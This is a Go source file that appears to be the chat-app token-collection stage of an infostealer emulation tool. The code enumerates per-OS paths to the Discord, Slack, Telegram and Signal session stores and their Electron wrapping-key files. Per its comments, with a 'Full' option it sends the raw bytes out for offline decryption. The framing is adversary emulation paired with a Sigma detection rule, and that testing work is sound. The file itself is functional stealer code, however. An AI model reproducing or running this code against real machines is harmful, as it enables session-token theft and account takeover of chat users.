package harvest

import (
	"context"
	"os"
	"path/filepath"
	"runtime"
)

// collectTokens locates chat/app session-token stores — the "chat/app
// token-grab" stage of the infostealer TTP emulation (T1528 / T1539).
//
// Commodity stealers scrape the Discord token out of the LevelDB and decrypt it
// on the host. This emulation does NOT: consistent with collectBrowser, it
// LOCATES the encrypted token store (Discord Local Storage LevelDB, the app's
// "Local State" wrapping key, Telegram tdata, Slack/Signal stores) and, with
// Full, exfiltrates the raw bytes for OFFLINE decryption — no on-host DPAPI
// unwrap, no memory scrape. Paired: detection/sigma/infostealer_chat_token_access.yml.
func collectTokens(ctx context.Context, opt Options) ([]Finding, error) {
	home := homeDir()
	if home == "" {
		return nil, nil
	}
	var out []Finding

	for _, app := range chatAppStores(home) {
		if err := ctx.Err(); err != nil {
			return out, err
		}
		// The Electron "Local State" holds the DPAPI/Keychain-wrapped key that
		// decrypts the token blob in Local Storage — needed for offline decrypt.
		if app.localState != "" && fileExists(app.localState) {
			out = append(out, artifactFinding(CollectorTokens, "app_local_state", app.localState,
				app.name+" wrapping key (offline decrypt)", true, opt))
		}
		if app.dir != "" && dirExists(app.dir) {
			out = append(out, dirArtifacts(CollectorTokens, "app_token_store", app.dir,
				app.name+" token/session store — decrypt offline", opt)...)
		}
		if app.file != "" && fileExists(app.file) {
			out = append(out, artifactFinding(CollectorTokens, "app_token_store", app.file,
				app.name+" session store — decrypt offline", true, opt))
		}
	}

	return out, nil
}

type chatApp struct {
	name       string
	dir        string // token/session store directory (LevelDB / tdata)
	file       string // single-file session store (alternative to dir)
	localState string // Electron wrapping-key file, if any
}

// chatAppStores returns the per-OS chat/app session-store locations.
func chatAppStores(home string) []chatApp {
	var out []chatApp
	add := func(a chatApp) { out = append(out, a) }

	switch runtime.GOOS {
	case "windows":
		roaming := os.Getenv("APPDATA")
		if roaming == "" {
			roaming = filepath.Join(home, "AppData", "Roaming")
		}
		for _, d := range []struct{ label, dir string }{
			{"Discord", "discord"}, {"Discord Canary", "discordcanary"}, {"Discord PTB", "discordptb"},
		} {
			base := filepath.Join(roaming, d.dir)
			add(chatApp{
				name:       d.label,
				dir:        filepath.Join(base, "Local Storage", "leveldb"),
				localState: filepath.Join(base, "Local State"),
			})
		}
		add(chatApp{name: "Slack", dir: filepath.Join(roaming, "Slack", "Local Storage", "leveldb"),
			localState: filepath.Join(roaming, "Slack", "Local State")})
		add(chatApp{name: "Telegram Desktop", dir: filepath.Join(roaming, "Telegram Desktop", "tdata")})
		add(chatApp{name: "Signal", file: filepath.Join(roaming, "Signal", "config.json"),
			dir: filepath.Join(roaming, "Signal", "sql")})
	case "darwin":
		app := filepath.Join(home, "Library", "Application Support")
		for _, d := range []struct{ label, dir string }{
			{"Discord", "discord"}, {"Discord Canary", "discordcanary"}, {"Discord PTB", "discordptb"},
		} {
			base := filepath.Join(app, d.dir)
			add(chatApp{
				name:       d.label,
				dir:        filepath.Join(base, "Local Storage", "leveldb"),
				localState: filepath.Join(base, "Local State"),
			})
		}
		add(chatApp{name: "Slack", dir: filepath.Join(app, "Slack", "Local Storage", "leveldb"),
			localState: filepath.Join(app, "Slack", "Local State")})
		add(chatApp{name: "Telegram Desktop", dir: filepath.Join(home, "Library", "Application Support", "Telegram Desktop", "tdata")})
		add(chatApp{name: "Signal", file: filepath.Join(app, "Signal", "config.json"),
			dir: filepath.Join(app, "Signal", "sql")})
	default: // linux
		cfg := filepath.Join(home, ".config")
		for _, d := range []struct{ label, dir string }{
			{"Discord", "discord"}, {"Discord Canary", "discordcanary"}, {"Discord PTB", "discordptb"},
		} {
			base := filepath.Join(cfg, d.dir)
			add(chatApp{
				name:       d.label,
				dir:        filepath.Join(base, "Local Storage", "leveldb"),
				localState: filepath.Join(base, "Local State"),
			})
		}
		add(chatApp{name: "Slack", dir: filepath.Join(cfg, "Slack", "Local Storage", "leveldb"),
			localState: filepath.Join(cfg, "Slack", "Local State")})
		add(chatApp{name: "Telegram Desktop", dir: filepath.Join(home, ".local", "share", "TelegramDesktop", "tdata")})
		add(chatApp{name: "Signal", file: filepath.Join(cfg, "Signal", "config.json"),
			dir: filepath.Join(cfg, "Signal", "sql")})
	}
	return out
}
